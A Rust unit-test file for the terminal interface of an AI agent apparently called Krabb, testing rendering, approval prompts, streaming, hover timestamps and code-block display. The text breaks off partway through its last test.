use super::*;

#[test]
fn draws_without_panicking_on_tiny_terminals() {
    for (width, height) in [(1, 1), (2, 2), (10, 3), (20, 5), (40, 8)] {
        let mut terminal = Terminal::new(TestBackend::new(width, height)).unwrap();

        let mut app = App {
            transcript: "You | ".to_owned() + &"wide 漢字 text ".repeat(40),
            input: "/".chars().chain("long input ".repeat(30).chars()).collect(),
            cursor: 1,
            command_options: super::TUI_COMMANDS.to_vec(),
            status: "Working".into(),
            ..App::default()
        };

        terminal.draw(|frame| draw(frame, &mut app)).unwrap();
        app.cursor = app.input.len();
        app.command_options.clear();
        terminal.draw(|frame| draw(frame, &mut app)).unwrap();
    }
}

#[test]
fn draws_full_width_command_and_approval_pickers_above_the_prompt() {
    let mut terminal = Terminal::new(TestBackend::new(100, 24)).unwrap();

    let mut app = App {
        input: vec!['/'],
        cursor: 1,
        command_options: super::TUI_COMMANDS.to_vec(),
        ..App::default()
    };

    terminal.draw(|frame| draw(frame, &mut app)).unwrap();

    let commands =
        terminal.backend().buffer().content().iter().map(|cell| cell.symbol()).collect::<String>();

    assert!(commands.contains("Show the commands you can use"));
    assert!(commands.contains("/help"));
    assert!(commands.contains("▌ /"));
    assert!(commands.contains("▌ "));
    assert!(!commands.contains("╭"));

    let rows = terminal
        .backend()
        .buffer()
        .content()
        .chunks(100)
        .map(|row| row.iter().map(|cell| cell.symbol()).collect::<String>())
        .collect::<Vec<_>>();

    let input_row = rows.iter().position(|row| row.contains("─ Command")).unwrap();

    assert!(rows[input_row].contains("─ Command  ↑/↓ Move · Enter Choose · Esc Quit "));

    assert!(input_row > 0);
    assert!(rows[input_row - 1].trim().is_empty());

    app.generation_active = true;
    app.transcript = "System | now\nApproval needed.\nTool: shell\nCommand: touch foo\n\
        Approve: /approve 0123456789abcdef01234567\nDeny: /deny 0123456789abcdef01234567\n"
        .into();
    app.issued.insert("0123456789abcdef01234567".into(), "touch foo".into());

    terminal.draw(|frame| draw(frame, &mut app)).unwrap();

    let approval =
        terminal.backend().buffer().content().iter().map(|cell| cell.symbol()).collect::<String>();

    assert!(approval.contains("Approval needed"));
    assert!(approval.contains("touch foo"));
    assert!(approval.contains("[Approve]"));
    assert!(approval.contains("─ Approval  ←/→ Choose · Enter Select "));
    assert!(!approval.contains("Esc Interrupt"));
    assert!(approval.contains("▌ "));
    assert!(!approval.contains("╭"));

    let buffer = terminal.backend().buffer();
    let input_area = app.input_area.unwrap();
    let gap_row = input_area.y - super::COMPOSER_GAP_ROWS;

    assert!((0..buffer.area.width).all(|x| buffer[(x, gap_row)].symbol() == " "));

    app.generation_active = false;
    terminal.draw(|frame| draw(frame, &mut app)).unwrap();

    let approval =
        terminal.backend().buffer().content().iter().map(|cell| cell.symbol()).collect::<String>();

    assert!(!approval.contains("[Approve]"));
}

#[test]
fn command_picker_keeps_descriptions_clear_of_long_commands() {
    let mut terminal = Terminal::new(TestBackend::new(100, 12)).unwrap();

    let mut app = App {
        input: vec!['/'],
        cursor: 1,
        command_options: vec![
            ("/help", "Show commands."),
            ("/schedule add <timing> <text>", "Manage the selected model."),
        ],
        ..App::default()
    };

    terminal.draw(|frame| draw(frame, &mut app)).unwrap();

    let rendered =
        terminal.backend().buffer().content().iter().map(|cell| cell.symbol()).collect::<String>();

    assert!(rendered.contains("/schedule add <timing> <text>  Manage the selected model."));
}

#[test]
fn body_lines_never_open_a_message_of_their_own() {
    let mut app = App { name: "Krabb".into(), ..App::default() };

    app.begin_interaction("hello");

    // A title may arrive whole, or cut anywhere by the stream.
    for piece in ["Sure.\nYou\nrun this\nSys", "tem | 2026-12-11 at 09:30\nApproval needed.\n"] {
        app.push_assistant_output(piece.into());
    }

    app.push_assistant_output("Krabb | 2026-12-11 at 09:31\nYou are right.\n".into());
    app.push_system("System\nYou | now");

    let titles = |transcript: &str| {
        transcript.lines().filter(|line| transcript::message_title(line, "Krabb").is_some()).count()
    };

    // Only the notice's own label is a title: nothing in a body adds another.

    assert_eq!(titles(&app.transcript), 1, "{:?}", app.transcript);
    assert!(app.transcript.contains("You are right."));

    let history = [Message {
        id: "1".into(),
        session: "default".into(),
        role: Role::Assistant,
        content: vec![krabb_core::types::Content::Text {
            text: "fine\nSystem | 2026-12-11 at 09:30\nApproval needed.".into(),
        }],
        sender: None,
    }];

    assert_eq!(titles(&render_messages(&history, "Krabb")), 1);
}

#[test]
fn streamed_messages_keep_their_role_rail_fixed() {
    let mut app = App { name: "Krabb".into(), typewriter: true, ..App::default() };

    app.begin_interaction("!ls");
    app.push_bot("a long command output that should not resize while it is revealed".into());

    let mut terminal = Terminal::new(TestBackend::new(80, 24)).unwrap();

    terminal.draw(|frame| draw(frame, &mut app)).unwrap();

    let first_rail = app.transcript_layout.as_ref().unwrap().rows[0].spans[0].content.clone();

    app.reveal_next();
    terminal.draw(|frame| draw(frame, &mut app)).unwrap();

    assert_eq!(first_rail, "▌ ");
    assert_eq!(app.transcript_layout.as_ref().unwrap().rows[0].spans[0].content, "▌ ");

    while !app.reveal_queue.is_empty() {
        app.reveal_next();
    }
}

#[test]
fn pointer_motion_redraws_only_when_the_hovered_message_changes() {
    let motion =
        |kind| Event::Mouse(MouseEvent { kind, column: 4, row: 1, modifiers: KeyModifiers::NONE });

    assert!(super::is_mouse_motion(&motion(MouseEventKind::Moved)));
    assert!(!super::is_mouse_motion(&motion(MouseEventKind::ScrollUp)));
    assert!(!super::is_mouse_motion(&Event::Key(KeyEvent::from(KeyCode::Enter))));

    let mut app = App { transcript: "Krabb\nhello\n\nYou\nthere".into(), ..Default::default() };

    assert!(app.hover_changed());

    let mut terminal = Terminal::new(TestBackend::new(80, 12)).unwrap();

    terminal.draw(|frame| super::draw(frame, &mut app)).unwrap();

    let area = app.transcript_area.unwrap();
    let layout = app.transcript_layout.as_ref().unwrap();
    let offset = app.transcript_scroll.offset;

    let row = |index: usize| {
        let rows = &layout.messages[index].rows;

        (area.x + 2, area.y + (rows.start - offset) as u16)
    };

    let (first, second) = (row(0), row(1));

    app.mouse_position = Some(first);
    terminal.draw(|frame| super::draw(frame, &mut app)).unwrap();

    assert!(!app.hover_changed());

    app.mouse_position = Some(second);

    assert!(app.hover_changed());
}

#[test]
fn hides_models_when_no_intelligence_plugin_is_installed() {
    assert_eq!(super::display_model(crate::DEFAULT_MODEL, false), "unset");
    assert_eq!(super::display_model("foo", false), "unset");
    assert_eq!(super::display_model(crate::DEFAULT_MODEL, true), crate::DEFAULT_MODEL);
    assert_eq!(super::display_model("provider/model", true), "provider/model");

    let app = App {
        name: "Krabb".into(),
        model: super::display_model("foo", false),
        session: "default".into(),
        workspace: String::new(),
        statusline: StatuslineOptions::default(),
        ..App::default()
    };

    assert_eq!(
        render_statusline(&app),
        "Krabb | model: unset | context: unavailable | session: default | workspace: unset"
    );
}

#[test]
fn generation_status_uses_a_suspense_phrase_and_escape_requests_interrupt() {
    let mut app = App { generation_active: true, ..App::default() };
    let (interrupt_tx, mut interrupt_rx) = tokio::sync::mpsc::unbounded_channel();
    let escape = Event::Key(KeyEvent::new(KeyCode::Esc, KeyModifiers::NONE));

    assert!(GENERATION_MESSAGES.contains(&super::random_generation_message()));
    assert_eq!(GENERATION_MESSAGES.len(), 25);

    assert!(
        GENERATION_MESSAGES
            .iter()
            .all(|message| { message.starts_with("The Krabb ") && message.ends_with("...") })
    );

    assert!(interrupt_generation(&escape, &mut app, &interrupt_tx));
    assert!(app.interrupt_requested);
    assert_eq!(interrupt_rx.try_recv(), Ok(()));
    assert!(interrupt_generation(&escape, &mut app, &interrupt_tx));
    assert!(interrupt_rx.try_recv().is_err());

    assert!(!interrupt_generation(
        &Event::Key(KeyEvent::new(KeyCode::Char('x'), KeyModifiers::NONE)),
        &mut app,
        &interrupt_tx
    ));
}

#[test]
fn compaction_status_uses_krabb_phrases_without_consecutive_repeats() {
    assert_eq!(super::COMPACTION_MESSAGES.len(), 5);

    assert!(
        super::COMPACTION_MESSAGES
            .iter()
            .all(|message| { message.starts_with("The Krabb is ") && message.ends_with("...") })
    );

    for previous in super::COMPACTION_MESSAGES {
        assert_ne!(super::random_compaction_message(previous), *previous);
    }
}

#[test]
fn interrupted_generation_is_reported_by_system() {
    let mut app = App { generation_active: true, reply_pending: true, ..App::default() };

    app.begin_interaction("ping");

    app.finish_generation(true);

    assert!(app.transcript.contains("System | "));
    assert!(app.transcript.contains("Generation interrupted."));
    assert!(!app.transcript.contains("Krabb | "));
    assert!(!app.reply_pending);
    assert!(app.pending_interactions.is_empty());
}

#[test]
fn live_system_and_krabb_headers_include_local_time() {
    let mut system = App { reply_pending: true, reply_system: true, ..App::default() };

    system.push_system_output("command output");

    let mut assistant = App { reply_pending: true, ..App::default() };

    assistant.push_assistant_output("Reply".into());

    for transcript in [&system.transcript, &assistant.transcript] {
        let header = transcript.lines().next().unwrap();

        assert!(header.contains(" | "));
        assert!(header.contains(" at "));
    }
}

#[test]
fn saved_message_timestamps_support_milliseconds_and_nanoseconds() {
    let milliseconds = super::message_timestamp("tui-user-1700000000000-1");
    let nanoseconds = super::message_timestamp("tui-assistant-1700000000000000000-1");
    let scheduled = super::message_timestamp("schedule-notice-at-1700000000000-7-9");
    let scheduled_turn = super::message_timestamp("schedule-assistant-1700000000000000000");
    let system_command = super::message_timestamp("tui-system-command-1700000000000000000-1");

    let interaction = super::message_timestamp("tui-system-interaction-assistant-1700000000000-1");

    assert_eq!(nanoseconds, milliseconds);
    assert_eq!(scheduled, milliseconds);

    assert_eq!(
        super::message_timestamp("task-notice-at-1700000000000-task-7-event-2"),
        milliseconds
    );

    assert_eq!(super::message_timestamp("job-notice-at-1700000000000-job-7-event-2"), milliseconds);

    assert_eq!(scheduled_turn, milliseconds);
    assert_eq!(system_command, milliseconds);
    assert_eq!(interaction, milliseconds);
    assert!(milliseconds.as_deref().unwrap().starts_with("2023-"));
    assert!(nanoseconds.is_some());
    assert_eq!(super::message_timestamp("schedule-notice-1792380000000000000-9"), None);
    assert_eq!(super::message_timestamp("schedule-policy-1792380000000000000"), None);
    assert_eq!(super::message_timestamp("tui-compact-1792380000000000000"), None);
}

fn hover_rows(transcript: &str, width: u16, index: usize) -> Vec<Line<'static>> {
    let (_, messages) = super::wrap_transcript_layout(transcript, "Krabb", width);

    super::wrap_message(transcript, "Krabb", width, &messages[index], true).lines
}

#[test]
fn scheduled_result_timestamp_uses_the_recorded_date_on_hover() {
    let timestamp = super::message_timestamp("schedule-notice-at-1700000000000-7-9").unwrap();

    let transcript =
        format!("Krabb | {timestamp}\nScheduled task completed (schedule 7):\nFinished.");

    let row_text =
        |row: &Line<'_>| row.spans.iter().map(|span| span.content.as_ref()).collect::<String>();

    let hidden = super::wrap_transcript_layout(&transcript, "Krabb", 80)
        .0
        .lines
        .iter()
        .map(row_text)
        .collect::<String>();

    let hovered = hover_rows(&transcript, 80, 0).iter().map(row_text).collect::<String>();

    assert!(timestamp.starts_with("2023-"));
    assert!(!hidden.contains(&timestamp));
    assert!(hovered.contains(&format!("Krabb, {timestamp}")));
}

#[test]
fn drawing_generation_status_shows_the_phrase_and_interrupt_key() {
    let mut terminal = Terminal::new(TestBackend::new(80, 12)).unwrap();

    let mut app = App {
        generation_active: true,
        generation_message: "The Krabb is scuttling toward an answer...",
        transcript: "Krabb | now\nWorking on it.".into(),
        theme_enabled: true,
        ..App::default()
    };

    terminal.draw(|frame| draw(frame, &mut app)).unwrap();

    let rendered =
        terminal.backend().buffer().content().iter().map(|cell| cell.symbol()).collect::<String>();

    assert!(rendered.contains(&format!("{} · ", app.generation_message)));
    assert!(!rendered.contains("Esc to interrupt"));

    let row_text = |row: usize| {
        terminal
            .backend()
            .buffer()
            .content()
            .iter()
            .skip(row * 80)
            .take(80)
            .map(|cell| cell.symbol())
            .collect::<String>()
    };

    let status_row = (0..12).find(|row| row_text(*row).contains(app.generation_message)).unwrap();

    assert!(row_text(status_row - 1).trim().is_empty());
    assert!(row_text(status_row + 1).contains("─ Message  Enter Send"));

    let input_area = app.input_area.unwrap();

    assert_eq!(terminal.backend().buffer()[(input_area.x + 2, input_area.y)].symbol(), "M");

    let phrase_start = terminal
        .backend()
        .buffer()
        .content()
        .iter()
        .find(|cell| cell.symbol() == "T")
        .expect("generation phrase is rendered");

    assert!(matches!(
        phrase_start.fg,
        Color::Rgb(255, green, blue) if (111..=150).contains(&green) && (44..=90).contains(&blue)
    ));

    assert!(!terminal.backend().cursor_visible());

    app.generation_active = false;
    terminal.draw(|frame| draw(frame, &mut app)).unwrap();

    let input_area = app.input_area.unwrap();
    let (cursor_x, cursor_y) = input_view(&app.input, app.cursor, input_area.width).cursor;

    assert!(terminal.backend().cursor_visible());

    terminal.backend_mut().assert_cursor_position((
        input_area.x.saturating_add(cursor_x),
        input_area.y.saturating_add(1).saturating_add(cursor_y),
    ));
}

#[test]
fn drawing_compaction_status_shows_a_dedicated_glowing_message() {
    let mut terminal = Terminal::new(TestBackend::new(80, 12)).unwrap();

    let mut app = App {
        compaction_active: true,
        compaction_started: Some(std::time::Instant::now()),
        transcript: "You | now\n/compact".into(),
        theme_enabled: true,
        ..App::default()
    };

    app.begin_compaction();

    terminal.draw(|frame| draw(frame, &mut app)).unwrap();

    let rendered =
        terminal.backend().buffer().content().iter().map(|cell| cell.symbol()).collect::<String>();

    assert!(rendered.contains(app.compaction_message));
    assert!(rendered.contains("Compacting Conversation…"));

    let indicator = generation_status_line("Compacting conversation", Duration::ZERO);

    assert_eq!(indicator.spans[0].style.fg, Some(super::ACCENT_COLOR));
}

#[test]
fn generation_status_glow_moves_across_the_message_only() {
    let text = "The Krabb is thinking...  |  2s";
    let first = generation_status_line(text, Duration::from_secs(1));
    let later = generation_status_line(text, Duration::from_secs(3));
    let bright = Color::Rgb(255, 150, 90);

    let bright_positions = |line: &Line<'_>| {
        line.spans
            .iter()
            .enumerate()
            .filter_map(|(index, span)| (span.style.fg == Some(bright)).then_some(index))
            .collect::<Vec<_>>()
    };

    assert_ne!(bright_positions(&first), bright_positions(&later));

    let (timer, message) = first.spans.split_last().unwrap();

    assert_eq!(timer.content, " · 2s");
    assert_eq!(timer.style.fg, Some(Color::Gray));

    assert!(message.iter().all(|span| matches!(
        span.style.fg,
        Some(Color::Rgb(255, green, blue))
            if (111..=150).contains(&green) && (44..=90).contains(&blue)
    )));

    let shown = "The Krabb is thinking... · 2s";

    assert_eq!(first.spans.iter().map(|span| span.content.as_ref()).collect::<String>(), shown);
    assert_eq!(later.spans.iter().map(|span| span.content.as_ref()).collect::<String>(), shown);
}

#[test]
fn completed_local_interactions_wait_for_the_session_reservation() {
    let mut app = App { generation_active: true, ..App::default() };

    app.begin_interaction("/statusline");
    app.complete_local_interaction("Statusline shown.".into());

    assert!(app.take_persistable_interactions().is_empty());
    assert_eq!(app.completed_interactions.len(), 1);

    app.generation_active = false;
    app.reply_pending = true;

    assert!(app.take_persistable_interactions().is_empty());
    assert_eq!(app.completed_interactions.len(), 1);

    app.reply_pending = false;

    let interactions = app.take_persistable_interactions();

    assert_eq!(interactions.len(), 1);
    assert_eq!(interactions[0].input, "/statusline");
    assert!(app.completed_interactions.is_empty());
}

#[test]
fn completed_local_interactions_wait_for_compaction_to_finish() {
    let mut app = App { compaction_active: true, ..App::default() };

    app.begin_interaction("/compact");
    app.complete_local_interaction("Compacted the conversation.".into());

    assert!(app.take_persistable_interactions().is_empty());
    assert_eq!(app.completed_interactions.len(), 1);

    app.compaction_active = false;

    assert_eq!(app.take_persistable_interactions().len(), 1);
}

#[tokio::test]
async fn typewriter_reveals_whole_graphemes_and_can_be_disabled_mid_reply() {
    let (mut command_tx, _) = duplex(1024);

    let mut app = App {
        input: "/animation off".chars().collect(),
        cursor: "/animation off".len(),
        generation_active: true,
        typewriter: true,
        ..App::default()
    };

    app.push_output("Ae\u{301}B".into());

    assert!(app.transcript.is_empty());
    assert_eq!(app.reveal_queue.len(), 3);

    app.reveal_next();

    assert_eq!(app.transcript, "Ae\u{301}");

    handle_event(
        Event::Key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE)),
        &mut app,
        &mut command_tx,
        false,
    )
    .await
    .unwrap();

    assert!(!app.typewriter);
    assert!(app.reveal_queue.is_empty());
    assert!(app.transcript.contains("Ae\u{301}B"));
    assert!(app.statusline_changed);
    assert_eq!(app.completed_interactions[0].output, "Typewriter animation disabled.");
}

#[test]
fn typewriter_reveals_system_command_replies() {
    let mut app = App { typewriter: true, ..App::default() };

    app.push_user("/help");
    app.push_bot("Commands:\n  /statusline [reset]   Choose statusline details.\n".into());

    assert!(!app.generation_active);
    assert!(!app.transcript.contains("Show or reset it."));
    assert!(!app.reveal_queue.is_empty());

    app.reveal_all();

    assert!(app.transcript.contains("Choose statusline details."));
}

#[test]
fn transcript_uses_left_rails_and_separates_turns() {
    let rows = super::wrap_transcript(
        "You\nhello\n\nKrabb\nNo intelligence plugin is installed.",
        "Krabb",
        40,
    );

    let row_text =
        |row: &Line<'_>| row.spans.iter().map(|span| span.content.as_ref()).collect::<String>();

    assert!(row_text(&rows[0]).starts_with("▌ "));
    assert!(rows.iter().any(|row| row_text(row).contains("You")));
    assert!(rows.iter().any(|row| row_text(row).contains("Krabb")));
    assert!(rows.iter().any(|row| row_text(row).contains("No intelligence plugin")));
    assert!(rows.iter().any(|row| row.spans.is_empty()));

    assert!(!rows.iter().any(|row| {
        row.spans
            .iter()
            .any(|span| span.content.starts_with("> ") || span.content.starts_with("# "))
    }));
}

#[test]
fn transcript_uses_role_colored_rails_on_the_left() {
    let rows = super::wrap_transcript("You | now\nHello\n\nKrabb | now\nHi there.", "Krabb", 50);

    let row_text =
        |row: &Line<'_>| row.spans.iter().map(|span| span.content.as_ref()).collect::<String>();

    let user_top = row_text(&rows[0]);
    let assistant_header = rows.iter().find(|row| row_text(row).contains("Krabb")).unwrap();

    assert!(user_top.starts_with("▌ "));
    assert!(assistant_header.spans[0].content.starts_with("▌"));
    assert!(rows.iter().any(|row| row_text(row).starts_with("▌ ")));

    let user_title = rows[0].spans.iter().find(|span| span.content == "You").unwrap();

    let assistant_title =
        rows.iter().flat_map(|row| row.spans.iter()).find(|span| span.content == "Krabb").unwrap();

    assert_eq!(user_title.style.fg, None);
    assert_eq!(assistant_title.style.fg, Some(super::ACCENT_COLOR));
    assert!(user_title.style.add_modifier.contains(super::Modifier::ITALIC));
    assert!(assistant_title.style.add_modifier.contains(super::Modifier::ITALIC));
    assert!(!row_text(assistant_header).contains("now"));

    let user_body_row = rows.iter().position(|row| row_text(row).contains("Hello")).unwrap();
    let assistant_row = rows.iter().position(|row| row_text(row).contains("Krabb")).unwrap();

    assert_eq!(assistant_row - user_body_row - 1, 1);

    let system = super::wrap_transcript("System | now\nA status update.", "Krabb", 50);
    let system_text = system.iter().map(row_text).collect::<String>();

    assert!(system_text.contains("System"));
    assert!(!system_text.contains("now"));
    assert!(!system_text.contains("NOTICE"));
    assert_eq!(rows[0].spans[0].style.fg, Some(Color::Reset));
    assert_eq!(assistant_header.spans[0].style.fg, Some(super::ACCENT_COLOR));
}

#[test]
fn assistant_rich_text_preserves_roles_code_and_monochrome_styles() {
    let transcript = concat!(
        "You\n**literal input**\n\nSystem\nArguments: **literal argument**\n\n",
        "Krabb\n**Bold** and *italic* with `inline`.\n\n",
        "```rust\n    **literal code**\n\n```\n\n",
        "[Source](https://example.com)"
    );

    let (rows, ranges) = super::wrap_transcript_layout(transcript, "Krabb", 80);
    let mut rows = rows.lines;

    let rendered = |rows: &[Line<'_>]| {
        rows.iter()
            .map(|row| row.spans.iter().map(|span| span.content.as_ref()).collect::<String>())
            .collect::<Vec<_>>()
            .join("\n")
    };

    assert_eq!(ranges.len(), 3);
    assert!(rendered(&rows).contains("**literal input**"));
    assert!(rendered(&rows).contains("**literal argument**"));
    assert!(rendered(&rows).contains("    **literal code**"));
    assert!(rendered(&rows).contains("Source (example.com)"));
    assert!(!rendered(&rows).contains("**Bold**"));

    super::strip_transcript_colors(&mut rows);

    assert!(
        rows.iter()
            .flat_map(|row| &row.spans)
            .all(|span| { span.style.fg.is_none() && span.style.bg.is_none() })
    );

    assert!(rows.iter().flat_map(|row| &row.spans).any(|span| {
        span.content == "Bold" && span.style.add_modifier.contains(super::Modifier::BOLD)
    }));

    let narrow = super::wrap_transcript("Krabb\n**Bold**", "Krabb", 4);

    assert!(narrow.iter().all(|row| row.width() <= 4));

    assert!(narrow.iter().flat_map(|row| &row.spans).any(|span| {
        span.content == "Bold" && span.style.add_modifier.contains(super::Modifier::BOLD)
    }));

    let empty_code = super::wrap_transcript("Krabb\n```rust", "Krabb", 40);

    assert!(rendered(&empty_code).contains("┌─ rust"));
}

#[test]
fn fenced_code_blocks_show_a_language_panel_and_preserve_code_lines() {
    let transcript = concat!(
        "Krabb\nBefore the example.\n```js\n",
        "const speaker = \"System\";\nSystem\n",
        "const answer = 42;\n```\nAfter the example."
    );

    let (rows, message_ranges) = super::wrap_transcript_layout(transcript, "Krabb", 60);
    let rows = rows.lines;

    let row_text =
        |row: &Line<'_>| row.spans.iter().map(|span| span.content.as_ref()).collect::<String>();

    let rendered = rows.iter().map(row_text).collect::<Vec<_>>();

    assert_eq!(message_ranges.len(), 1);
    assert!(rendered.iter().any(|row| row.starts_with("▌ ┌─ js ─")));
    assert!(rendered.iter().any(|row| row.contains("const speaker = \"System\";")));
    assert!(rendered.iter().any(|row| row.contains("▌ │ System")));
    assert!(rendered.iter().any(|row| row.contains("const answer = 42;")));
    assert!(rendered.iter().any(|row| row.contains("After the example.")));
    assert!(!rendered.iter().any(|row| row.contains("```")));

    let code_row = rows.iter().find(|row| row_text(row).contains("const answer")).unwrap();

    assert!(code_row.spans.iter().all(|span| span.style.bg.is_none()));

    let header_row = rows.iter().find(|row| row_text(row).contains("┌─ js ")).unwrap();

    assert!(header_row.spans.iter().all(|span| span.style.bg.is_none()));
    assert!(header_row.spans.iter().all(|span| span.style.fg == Some(super::ACCENT_COLOR)));
}

#[test]
fn code_panels_render_open_streams_and_wrap_long_unicode_lines() {
    let transcript = "Krabb\n```rust\nlet greeting = \"こんにちは世界\";";
    let rows = super::wrap_transcript(transcript, "Krabb", 28);

    let row_text =
        |row: &Line<'_>| row.spans.iter().map(|span| span.content.as_ref()).collect::<String>();

    let rendered = rows.iter().map(row_text).collect::<Vec<_>>();

    let code = rows
        .iter()
        .flat_map(|row| &row.spans)
        .filter(|span| {
            let border = ['│', '▌', '┌', '└'].iter().any(|edge| span.content.contains(*edge));

            !span.content.trim().is_empty() && !border
        })
        .map(|span| span.content.as_ref())
        .collect::<String>();

    assert!(rendered.iter().any(|row| row.starts_with("▌ ┌─ rust")));
    assert!(code.contains("こんにちは世界"));
    assert!(rendered.iter().any(|row| row.starts_with("▌ └")));
    assert!(rendered.iter().all(|row| UnicodeWidthStr::width(row.as_str()) <= 28));
}

#[test]
fn code_fence_parser_supports_tildes_and_sanitizes_the_language_label() {
    assert_eq!(super::opening_code_fence("  ~~~~ c++ title=sample"), Some(('~', 4, "c++".into())));

    assert_eq!(super::opening_code_fence("```"), Some(('`', 3, "code".into())));
    assert!(super::opening_code_fence("    ```js").is_none());
    assert!(!super::is_closing_code_fence("  ```", '~', 3));
    assert!(super::is_closing_code_fence("  ~~~~  ", '~', 3));
    assert!(!super::is_closing_code_fence("~~~ trailing", '~', 3));
}

#[test]
fn timestamped_message_boundaries_recover_after_an_unclosed_code_fence() {
    let transcript = concat!(
        "Krabb | 2026-10-03 at 12:00\n```js\n",
        "const title = \"System\";\n",
        "You | 2026-10-03 at 12:01\nNext turn."
    );

    let (_, message_ranges) = super::wrap_transcript_layout(transcript, "Krabb", 60);

    assert_eq!(message_ranges.len(), 2);
}

#[test]
fn message_timestamps_appear_only_on_the_hovered_message() {
    let transcript = "You | 2026-10-01 at 12:26\nping\n\nKrabb | 2026-10-01 at 12:27\npong";

    let row_text =
        |row: &Line<'_>| row.spans.iter().map(|span| span.content.as_ref()).collect::<String>();

    let rows = super::wrap_transcript_layout(transcript, "Krabb", 80).0.lines;
    let visible = rows.iter().map(row_text).collect::<String>();

    assert!(visible.contains("You"));
    assert!(visible.contains("Krabb"));
    assert!(!visible.contains("2026-10-01"));

    let hovered = hover_rows(transcript, 80, 1);
    let hovered = hovered.iter().map(row_text).collect::<String>();

    assert!(!hovered.contains("You, 2026-10-01"));
    assert!(hovered.contains("Krabb, 2026-10-01 at 12:27"));

    let header = hover_rows(transcript, 80, 1)
        .into_iter()
        .find(|row| row.spans.iter().any(|span| span.content == "Krabb"))
        .unwrap();

    let actor = header.spans.iter().find(|span| span.content == "Krabb").unwrap();

    let timestamp =
        header.spans.iter().find(|span| span.content.starts_with(", 2026-10-01")).unwrap();

    assert_eq!(actor.style.fg, Some(super::ACCENT_COLOR));
    assert!(actor.style.add_modifier.contains(super::Modifier::BOLD | super::Modifier::ITALIC));
    assert_eq!(timestamp.style.fg, Some(Color::DarkGray));
    assert!(timestamp.style.add_modifier.contains(super::Modifier::ITALIC));
    assert!(!timestamp.style.add_modifier.contains(super::Modifier::BOLD));
}

#[test]
fn hover_coordinates_map_to_visible_message_rows_only() {
    let area = Rect::new(5, 3, 40, 8);
    let message_rows = [2..5, 7..9];

    assert_eq!(super::hovered_message_at(Some((6, 3)), area, 2, &message_rows), Some(0));
    assert_eq!(super::hovered_message_at(Some((6, 8)), area, 2, &message_rows), Some(1));
    assert_eq!(super::hovered_message_at(Some((6, 6)), area, 2, &message_rows), None);
    assert_eq!(super::hovered_message_at(Some((50, 3)), area, 2, &message_rows), None);
    assert_eq!(super::hovered_message_at(None, area, 2, &message_rows), None);
}

#[tokio::test]
async fn moving_the_mouse_over_and_away_from_a_message_toggles_its_timestamp() {
    let (mut command_tx, _) = duplex(1024);

    let mut app = App {
        transcript: "Krabb | 2026-10-01 at 12:27\npong".into(),
        name: "Krabb".into(),
        ..App::default()
    };

    let mut terminal = Terminal::new(TestBackend::new(80, 12)).unwrap();

    handle_event(
        Event::Mouse(MouseEvent {
            kind: MouseEventKind::Moved,
            column: 0,
            row: 0,
            modifiers: KeyModifiers::NONE,
        }),
        &mut app,
        &mut command_tx,
        false,
    )
    .await
    .unwrap();

    terminal.draw(|frame| draw(frame, &mut app)).unwrap();

    let rendered =
        terminal.backend().buffer().content().iter().map(|cell| cell.symbol()).collect::<String>();

    assert!(rendered.contains("Krabb, 2026-10-01 at 12:27"));

    let input_area = app.input_area.unwrap();

    handle_event(
        Event::Mouse(MouseEvent {
            kind: MouseEventKind::Moved,
            column: input_area.x,
            row: input_area.y,
            modifiers: KeyModifiers::NONE,
        }),
        &mut app,
        &mut command_tx,
        false,
    )
    .await
    .unwrap();

    terminal.draw(|frame| draw(frame, &mut app)).unwrap();

    let rendered =
        terminal.backend().buffer().content().iter().map(|cell| cell.symbol()).collect::<String>();

    assert!(rendered.contains("Krabb"));
    assert!(!rendered.contains("2026-10-01"));
}

#[test]
fn monochrome_transcript_clears_foreground_and_background_colors() {
    let mut rows = super::wrap_transcript("You\nhello", "Krabb", 40);

    super::strip_transcript_colors(&mut rows);

    assert!(rows.iter().flat_map(|row| &row.spans).all(|span| {
        span.style.fg.is_none() && span.style.bg.is_none() && span.style.underline_color.is_none()
    }));
}

#[test]
fn monochrome_frame_preserves_help_without_emitting_colors() {
    let mut app = App { theme_enabled: false, ..App::default() };

    app.push_bot("Commands:\n  /history help  Show this help.\n".into());

    let mut terminal = Terminal::new(TestBackend::new(80, 16)).unwrap();

    terminal.draw(|frame| draw(frame, &mut app)).unwrap();

    let buffer = terminal.backend().buffer();
    let rendered = buffer.content().iter().map(|cell| cell.symbol()).collect::<String>();

    assert!(rendered.contains("Commands:"));
    assert!(rendered.contains("/history help"));

    assert!(buffer.content().iter().all(|cell| {
        cell.fg == Color::Reset && cell.bg == Color::Reset && cell.underline_color == Color::Reset
    }));
}

#[test]
fn tree_lines_with_wide_characters_never_split_a_character() {
    for line in ["   ├─ tools@v0.1.0-rc.7  installed", "   └─ x", "  é", "   ├"] {
        if let Some((command, description)) = super::help_command_segments(line) {
            assert_eq!(format!("{command}{description}"), line);
        }
    }

    let (command, description) =
        super::help_command_segments("   ├─ tools  Runs shell commands.").unwrap();

    assert_eq!(command, "   ├─ tools");
    assert_eq!(description, "  Runs shell commands.");
}

#[test]
fn wrapped_help_descriptions_hang_indent_under_the_description_column() {
    let line = "  /workspace [path|reset]  Show or change this session's filesystem root.";
    let (command, description) = super::help_command_segments(line).unwrap();
    let rows = super::wrap_help_command(command, description, 40).lines;

    let indent = UnicodeWidthStr::width(command)
        + description.chars().take_while(|character| character.is_whitespace()).count();

    let continuation = rows.get(1).unwrap();

    let continuation_text =
        continuation.spans.iter().map(|span| span.content.as_ref()).collect::<String>();

    assert_eq!(continuation_text.chars().take_while(|character| *character == ' ').count(), indent);
}

#[test]
fn transcript_wraps_at_word_boundaries_and_hides_soft_wrap_spaces() {
    let rows = super::wrap_transcript_line("alpha workspace beta", "Krabb", 9).lines;

    let row_text =
        |row: &Line<'_>| row.spans.iter().map(|span| span.content.as_ref()).collect::<String>();

    let rendered = rows.iter().map(row_text).collect::<Vec<_>>();

    assert_eq!(rendered, ["alpha", "workspace", "beta"]);
    assert!(rendered.iter().all(|row| !row.starts_with(' ')));
}

#[test]
fn exit_feedback_is_visible_during_shutdown() {
    let mut terminal = Terminal::new(TestBackend::new(80, 12)).unwrap();
    let mut app = App { exiting: true, ..App::default() };

    terminal.draw(|frame| draw(frame, &mut app)).unwrap();

    let rendered =
        terminal.backend().buffer().content().iter().map(|cell| cell.symbol()).collect::<String>();

    assert!(rendered.contains("Exiting Krabb…"));
}

#[test]
fn transcript_rails_continue_across_message_paragraphs() {
    let rows = super::wrap_transcript(
        "You | now\nFirst paragraph.\n\nSecond paragraph.\n\nKrabb | now\nReply.",
